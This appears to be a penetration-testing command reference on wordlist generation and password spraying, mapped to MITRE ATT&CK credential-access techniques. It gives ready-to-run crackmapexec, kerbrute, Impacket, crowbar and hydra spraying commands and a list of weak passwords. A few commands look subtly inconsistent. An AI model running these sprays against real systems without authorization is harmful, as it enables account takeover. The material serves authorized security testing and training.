# cracking-passwords (continued - part 2)

- [T1003](https://attack.mitre.org/techniques/T1003/) OS Credential Dumping — see also `attacking-active-directory`
- [T1003.002](https://attack.mitre.org/techniques/T1003/002/) Security Account Manager — see also `escalating-windows-privileges`
- [T1003.008](https://attack.mitre.org/techniques/T1003/008/) /etc/passwd and /etc/shadow — see also `escalating-linux-privileges`
- [T1110](https://attack.mitre.org/techniques/T1110/) Brute Force
- [T1110.002](https://attack.mitre.org/techniques/T1110/002/) Password Cracking
- [T1110.003](https://attack.mitre.org/techniques/T1110/003/) Password Spraying — see also `attacking-active-directory`
- [T1558.003](https://attack.mitre.org/techniques/T1558/003/) Kerberoasting — see also `attacking-active-directory`

**Lateral Movement** (TA0008)

- [T1550.002](https://attack.mitre.org/techniques/T1550/002/) Pass the Hash — see also `attacking-active-directory`

Detection content for any of these: `engineering-detections`. Proactive search: `hunting-threats`. Post-compromise: `responding-to-incidents`.

<!-- attack:end -->

---

## Reference: `references/wordlist-generation-and-spraying.md`

# Wordlist Generation and Credential Spraying Reference

Command reference for building targeted wordlists and executing password
spraying against network services. This is the reference-heavy companion to
the `cracking-passwords` skill; the core cracking methodology (hash
identification, hashcat, and John usage) stays inline in `SKILL.md`.

## Contents

- [Wordlist Generation](#wordlist-generation)
  - [CeWL (Web Scraping)](#cewl-web-scraping)
  - [crunch](#crunch)
  - [John Mutation Rules](#john-mutation-rules)
  - [Maskprocessor](#maskprocessor)
  - [CUPP (User Profile)](#cupp-user-profile)
- [Credential Spraying](#credential-spraying)
  - [Spray Weak Passwords](#spray-weak-passwords)
  - [SMB Password Spray](#smb-password-spray)
  - [Kerberos Password Spray](#kerberos-password-spray)
  - [RDP Password Spray](#rdp-password-spray)

## Wordlist Generation

### CeWL (Web Scraping)
```bash
# Generate wordlist from website
cewl -d 2 -m 5 -w wordlist.txt https://example.com

# Include email addresses
cewl -e -d 2 -m 5 -w wordlist.txt https://example.com
```

### crunch
```bash
# Generate all combinations
crunch 6 8 -t Pass@@@ -o wordlist.txt
# @=lowercase, ,=uppercase, %=numbers, ^=symbols

# Generate passwords between 6-8 chars
crunch 6 8 abcdefg123 -o wordlist.txt

# Pattern-based (e.g., Month+Year)
crunch 10 10 -t @@@@@@@%%% -o wordlist.txt
```

### John Mutation Rules
```bash
# Generate mutations
john --wordlist=base.txt --rules --stdout > mutated.txt

# Custom rule
# In john.conf:
[List.Rules:CustomRule]
l                 # lowercase all
u                 # uppercase all
c                 # capitalize
$[0-9]           # append digit
^[0-9]           # prepend digit
```

### Maskprocessor
```bash
# Generate based on mask
mp64.exe ?u?l?l?l?l?d?d?d
mp64.exe -1 ?l?u -2 ?d?s ?1?1?1?1?2?2
```

### CUPP (User Profile)
```bash
# Interactive wordlist generator based on target info
python3 cupp.py -i
```

## Credential Spraying

### Spray Weak Passwords
```bash
# Common weak passwords
Password123
Welcome123
Company123
Spring2024
Summer2024
```

### SMB Password Spray
```bash
# crackmapexec
crackmapexec smb 10.10.10.0/24 -u users.txt -p 'Password123' --continue-on-success

# Single password, multiple users
crackmapexec smb 10.10.10.10 -u users.txt -p 'Password123'
```

### Kerberos Password Spray
```bash
# kerbrute
kerbrute passwordspray -d domain.local users.txt Password123

# Impacket
for user in $(cat users.txt); do
  GetNPUsers.py domain.local/${user}:Password123 -dc-ip 10.10.10.10 -no-pass -request
done
```

### RDP Password Spray
```bash
# crowbar
crowbar -b rdp -s 10.10.10.10/32 -U users.txt -c 'Password123'

# hydra (be careful - noisy!)
hydra -L users.txt -p 'Password123' rdp://10.10.10.10
```
